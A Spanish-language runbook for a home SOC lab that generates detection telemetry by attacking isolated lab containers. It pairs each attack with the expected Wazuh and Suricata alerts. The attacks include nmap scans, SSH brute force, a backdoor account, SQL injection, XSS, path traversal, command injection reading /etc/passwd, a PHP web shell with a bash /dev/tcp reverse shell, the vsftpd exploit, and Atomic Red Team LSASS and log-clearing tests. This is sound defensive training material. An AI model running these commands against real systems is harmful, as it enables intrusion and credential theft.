# 03 · Escenarios de ataque (generación de telemetría)

> ⚠️ **Solo dentro del lab.** Todos los objetivos son contenedores en `172.30.0.0/24`, una red sin salida a internet. No apuntes estas herramientas a ninguna otra IP.

Cada escenario sigue el mismo formato de runbook: **objetivo → comandos → telemetría esperada → alerta esperada → preguntas del analista**. Después de cada uno, buscá la alerta en el dashboard y anotá el tiempo entre ataque y alerta (tu *MTTD* del lab).

Variables usadas:

```bash
WEB=172.30.0.20; SSH=172.30.0.30; MSF=172.30.0.40
```

---

## E1 · Reconocimiento de red (T1046)

```bash
sudo nmap -sS -T4 -p- $MSF          # SYN scan de todos los puertos
sudo nmap -sV -sC -p21,22,80,139,445 $MSF $WEB $SSH
```

- **Telemetría:** Suricata ve cientos de SYN desde 172.30.0.1.
- **Alertas:** `100131` (firma SOCLAB 9000005) y `100134` (firmas `ET SCAN …` de ET Open, por ejemplo la del User-Agent de Nmap Scripting Engine).
- **Preguntas:** ¿Qué puertos quedaron expuestos? ¿Qué servicios desactualizados encontró `-sV`?

## E2 · Fuerza bruta SSH (T1110.001)

```bash
printf "root\nadmin\nsoporte\ntest\nubuntu\n" > /tmp/users.txt
printf "123456\nadmin\nqwerty\nletmein\npassword123\ntoor\n" > /tmp/pass.txt
hydra -L /tmp/users.txt -P /tmp/pass.txt -t 4 ssh://$SSH
```

- **Telemetría:** `lab/logs/victim-ssh/auth.log` con `Failed password` / `Invalid user`.
- **Alertas:** `5760`/`5710` (Wazuh) → `100101` y `100102` (correlación propia por IP). Como hydra encuentra `admin:password123` y `soporte:qwerty`, también salta **`100103` nivel 15: login exitoso después de fuerza bruta**.
- **Preguntas:** ¿Qué cuentas se comprometieron? ¿Cuántos intentos hubo antes del éxito?

## E3 · Persistencia: cuenta nueva (T1136.001)

```bash
ssh admin@$SSH                       # clave: password123
sudo useradd -m -s /bin/bash backup-svc && echo 'backup-svc:Backdoor1!' | sudo chpasswd
exit
```

- **Alertas:** `5402` (sudo ejecutado), `5902` → `100121` (cuenta creada).
- **Preguntas:** ¿Quién creó la cuenta y desde qué sesión? (correlacioná con E2 por IP y hora).

## E4 · Escaneo de la app web (T1595.002)

```bash
sudo apt install -y nikto   # si no está
nikto -h http://$WEB
```

- **Alertas:** `100113` (User-Agent de escáner), más muchos `31101` (errores 4xx) y firmas ET Open.

## E5 · SQL Injection en DVWA (T1190)

Manual, en Firefox (DVWA nivel Low → *SQL Injection*):

```
1' UNION SELECT user, password FROM users#
```

Automatizado (necesitás la cookie de sesión de DVWA, la ves con F12 → Storage):

```bash
sqlmap -u "http://$WEB/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<tu_cookie>; security=low" --batch --dbs
```

- **Alertas:** `100110` (URI con `UNION SELECT`, `sleep(`, `information_schema`), `100113` (UA sqlmap), Suricata `9000001` → `100132`.
- **Preguntas:** ¿Se extrajeron hashes? ¿Qué tablas consultó sqlmap? (mirá `data.url` en las alertas).

## E6 · XSS y Path Traversal (T1190)

```
http://172.30.0.20/vulnerabilities/xss_r/?name=<script>alert(1)</script>
http://172.30.0.20/vulnerabilities/fi/?page=../../../../../../etc/passwd
```

- **Alertas:** `100112` (XSS) y `100114` (LFI/traversal).

## E7 · Command Injection (T1059.004)

DVWA → *Command Injection* → en el campo IP:

```
127.0.0.1; id; cat /etc/passwd; uname -a
```

- **Telemetría:** el request es POST, así que **no aparece en el access.log**. Lo ven dos sensores: auditd (Apache, como `www-data`, ejecuta `sh`, `id`, `cat`) y Suricata (cuerpo HTTP).
- **Alertas:** `100120` (por cada proceso de www-data) y `9000002` → `100132`.
- **Lección:** por eso un SOC necesita visibilidad de **host** además de logs web.

## E8 · Web shell + reverse shell (T1505.003, T1059.004)

1. Creá la web shell: `echo '<?php system($_GET["c"]); ?>' > /tmp/shell.php`
2. DVWA → *File Upload* → subí `shell.php`.
3. En Kali: `nc -lvnp 4444`
4. Disparala (172.30.0.1 es Kali vista desde la red del lab):

```bash
curl "http://$WEB/hackable/uploads/shell.php?c=id"
curl "http://$WEB/hackable/uploads/shell.php" --get \
  --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/172.30.0.1/4444 0>&1'"
```

- **Alertas:** `554` (FIM: archivo nuevo en `webroot-watch`), `100120` y `100122` (www-data ejecutó bash/nc/python: reverse shell).
- **Preguntas:** ¿Cuál fue el primer comando que corrió el atacante? Construí la línea de tiempo con FIM + auditd + access.log.

## E9 · Explotación de Metasploitable: backdoor vsftpd 2.3.4 (T1190)

```bash
msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS $MSF; run"
```

- **Alertas:** Suricata `9000003` (USER con `:)`) y `9000004` (conexión al puerto 6200) → `100133` nivel 14.
- **Nota:** Metasploitable no tiene agente: este escenario demuestra detección **solo por red**.

## E10 · Kill chain completa (ejercicio final)

Encadená E1 → E2 → E3 → E5 → E8 en una sola sesión, y después, sin mirar tus notas, investigá **solo desde los dashboards**:

1. Dashboard *MITRE ATT&CK* → mapa de calor: ¿se ve la progresión Reconnaissance → Credential Access → Persistence → Execution?
2. Armá la línea de tiempo y escribí el reporte con la plantilla de [06-respuesta.md](06-respuesta.md).
3. Sacá capturas para `images/` del README.

## Fase 2 (opcional) · Windows

Si sumás una VM Windows (ver [07-extension-windows.md](07-extension-windows.md)), podés usar **Atomic Red Team** (gratis) para generar telemetría mapeada a MITRE ATT&CK:

```powershell
Invoke-AtomicTest T1059.001 -TestNumbers 1   # PowerShell codificado → 100150
Invoke-AtomicTest T1003.001 -TestNumbers 2   # acceso a LSASS        → 100151
Invoke-AtomicTest T1053.005 -TestNumbers 1   # tarea programada      → 100152
Invoke-AtomicTest T1547.001 -TestNumbers 1   # clave Run             → 100153
Invoke-AtomicTest T1070.001 -TestNumbers 1   # borrar logs           → 100160
```

(Los números de test cambian entre versiones de Atomic Red Team: listalos con `Invoke-AtomicTest T1003.001 -ShowDetailsBrief`.)
